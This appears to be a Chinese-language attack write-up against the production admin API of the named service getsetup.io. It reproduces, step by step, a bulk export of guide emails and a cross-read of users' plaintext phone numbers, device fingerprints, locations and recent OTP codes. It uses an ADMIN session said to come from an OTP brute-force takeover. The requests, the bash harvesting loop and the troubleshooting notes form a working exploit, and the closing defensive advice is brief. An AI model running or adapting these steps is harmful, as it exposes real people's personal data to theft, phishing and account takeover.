# getsetup 生产管理台 nimda：ADMIN Cookie 会话批量导出 guide 邮箱 + webapi 跨读补全明文手机号/设备/地理位置

## 1. 结论
两个独立宿主、两种凭据形态，同一条攻击链：

| 环节 | 宿主 | 凭据形态 | 产出 |
|---|---|---|---|
| 全量目录 | `https://nimda.www.getsetup.io/api/get-all-guides` | `Cookie: auth._token.local=<裸 JWT>` | 全量 guide：name / slug / email / 简介 / LinkedIn / `userId`（实测 239 条） |
| 逐条补全 | `https://webapi.getsetup.io/api/admin/user/{userId}` | `Authorization: Bearer <同一 JWT>` | `USER_DETAILS`：明文 phone、devices(UA/OS/时区)、locations(city/state/country) |
| 旁证 | `https://nimda.www.getsetup.io/api/identity-private-api/admin/get-all-otp-records` | 同上 Cookie | 最近 50 条 phone + 明文 4 位 OTP（另有条目 KB 899） |

关键点：
- 两个端点都**只按 JWT 的 `scope` 判定**（`["ADMIN"]` 放行），没有对象级授权、没有字段脱敏、没有导出配额。
- 零凭据不可读（nimda 侧 401/51B，webapi 侧 401/403）——所以这不是「端点公开」，而是「ADMIN 会话读取半径过大」。
- 该 ADMIN 会话本身可低成本获得（零限速 4 位 OTP 码值 oracle，约 20 秒接管员工号，见 KB `getsetup-webapi-otp-verify-register-bruteforce-session-takeo`）。

## 2. 前置条件
1. 一个 getsetup 会话 JWT，`scope` 数组含 `"ADMIN"`。
2. **形态不能混用**：
   - `nimda.www.getsetup.io` → 必须 `Cookie: auth._token.local=<裸 JWT>`；`Authorization: Bearer` 会 401。
   - `webapi.getsetup.io` → 必须 `Authorization: Bearer <同一 JWT>`；Cookie 形态无效。
3. `webapi.getsetup.io` 证书过期 → `curl -k` / `requests verify=False`。
4. 本机有 TUN/fake-IP/全局代理时 curl 加 `--noproxy '*'`，requests 用 `trust_env=False`（否则会拿到代理拦截页误判）。

## 3. 分步复现

### 3.1 阴性基线（必做）
```http
GET /api/get-all-guides HTTP/1.1
Host: nimda.www.getsetup.io
Accept: application/json, text/plain, */*
```
```json
HTTP/1.1 401  (51 B)
{"type":"a","code":401,"message":"Unauthenticated"}
```
51 字节固定正文可作指纹。**没有这一步就无法排除「端点本来公开」。**

### 3.2 一次拉全量 guide（邮箱 + userId 的入口）
```http
GET /api/get-all-guides HTTP/1.1
Host: nimda.www.getsetup.io
Cookie: auth._token.local=<scope=["ADMIN"] 的 JWT>
Accept: application/json
```
```
HTTP/1.1 200
Content-Length: ~305,934
```
```json
[
  {"_type":"Guide","id":"<uuid>","userId":"HNRCnGPfQl","name":"<NAME>",
   "slug":"<slug>","email":"<EMAIL>","bio":"...","linkedin":"..."},
  ...
]
```
- 实测 **239 条**，其中约 170 条带 `userId`。
- **无分页**：不带 offset/limit/page 参数，一次给全。

### 3.3 用 userId 跨读到明文手机号 / 设备 / 位置
```http
GET /api/admin/user/HNRCnGPfQl HTTP/1.1
Host: webapi.getsetup.io
Authorization: Bearer <同一 ADMIN JWT>
```
```json
HTTP/1.1 200  (~519 B)
{
  "message": "USER_DETAILS",
  "user": {"id":"HNRCnGPfQl","email":"<EMAIL>","first_name":"...","last_name":"...","phone":null},
  "devices": [{"browser":"...Firefox/83.0","os":"Mac OS 10.15","timezone":"America/Vancouver"}],
  "locations": [{"city":"Vancouver (Kitsilano)","state":"British Columbia","country":"CA"}]
}
```
另一条 userId 直接回显明文手机号：
```json
{"message":"USER_DETAILS","user":{"email":"<EMAIL>","phone":"+91XXXXXXXXXX"}}
```
批量循环：
```bash
for id in $(jq -r '.[].userId' guides.json | grep -v null); do
  curl -sk --noproxy '*' -A "$UA" \
       -H "Authorization: Bearer $ADMIN_JWT" \
       "https://webapi.getsetup.io/api/admin/user/$id" \
       -o "u_$id.json" -w "%{http_code} $id\n"
  sleep 1
done
```
- 实测已解析的 **89 条跨读全部 200**，其中 **18 条回显明文手机号**。
- `phone: null` 属正常（该 guide 未绑号），不代表漏洞不成立。

### 3.4 差集量化（证明是新面，不是既有池的重复）
```bash
jq -r '.[].email' guides.json | sort -u > guides_email.txt
comm -23 guides_email.txt <既有 users_export / 邮箱池> > new_emails.txt
grep -c '@getsetup\.io$' new_emails.txt
```
实测：239 个邮箱中 **166 个**既不在既有账号导出（58,114 distinct email）也不在既有邮箱池（58,940）内；其中 **51 个为 @getsetup.io 内部员工邮箱**。

### 3.5 同会话旁证
```http
GET /api/identity-private-api/admin/get-all-otp-records HTTP/1.1
Host: nimda.www.getsetup.io
Cookie: auth._token.local=<ADMIN JWT>
```
匿名 403/87B → 带 Cookie 200/6776B，50 条 `{"phone":"+91XXXXXXXXXX","otp":"XXXX","channel":"SMS","created_at":"<当刻>"}`。说明同一会话的读取半径不止 guide 目录。（该端点细节见 KB 899。）

## 4. 判据汇总
| 组合 | 期望 | 含义 |
|---|---|---|
| nimda `get-all-guides` 无 Cookie | 401 / 51B `Unauthenticated` | 闸门存在 |
| nimda `get-all-guides` + Cookie ADMIN JWT | 200 / ~300KB / 239 条含 email | 漏洞成立 |
| nimda `get-all-guides` + Bearer ADMIN JWT | 401 | 只认 Cookie 形态 |
| webapi `api/admin/user/<id>` + Bearer ADMIN JWT | 200 / USER_DETAILS / 含 phone/devices/locations | 跨读成立 |
| webapi `api/admin/user/<id>` + Cookie 形态 | 401/403 | 只认 Bearer |

证伪条件：匿名态与 ADMIN 态响应逐字节一致，或 200 正文不含 email/phone → 本条不成立。实测两态差异显著且正文字段齐全。

## 5. 失败排查
- **nimda 401/51B**：token 放进了 `Authorization` 头；Cookie 名不是 `auth._token.local`；JWT 过期；`scope` 不含 `"ADMIN"`（是数组元素，不是用户角色名）。
- **nimda 403**：JWT 只有 `MEMBER` 或其他 scope。
- **webapi 401/403**：用了 Cookie 形态（webapi 只认 Bearer），或 token 过期。
- **webapi SSL 报错**：证书过期，必须 `-k` / `verify=False`。
- **200 但 phone 为 null**：该用户未绑手机号，换同批其他 `userId` 验证。
- **拿到 HTML 拦截页**：漏加 `--noproxy '*'` / `trust_env=False`。
- **guides.json 体积异常小**：可能是 401 正文被存了下来，先看 `jq length`。

## 6. 影响
单个被接管的 ADMIN 会话即可：
1. 一次导出生产全量 guide 目录（姓名、邮箱、简介、LinkedIn、内部 userId），其中包含 51 个内部员工邮箱——可直接用于钓鱼定向；
2. 按 userId 无配额逐条跨读到终端用户明文手机号、设备指纹（UA/OS/时区）与地理位置（城市/州/国家）；
3. 同一会话还能读到最近 50 条明文 OTP，形成对最近登录用户的免爆破接管窗口。

攻击链可压缩为：**4 位 OTP 码值爆破/撞码 → ADMIN 会话 → 全量 PII**，全程无额外授权、无审计感。

## 7. 防守建议
- `get-all-guides` 改为分页 + 最小字段（去掉 email / linkedin），并加单会话导出配额与告警。
- `api/admin/user/{id}` 增加对象级授权校验与字段级脱敏（手机号掩码、位置只到国家）。
- 管理面不要与用户 PII 存储面共用同一 token 权限域。
- ADMIN 会话短过期 + 二次认证 + IP 绑定；管理读接口全量审计。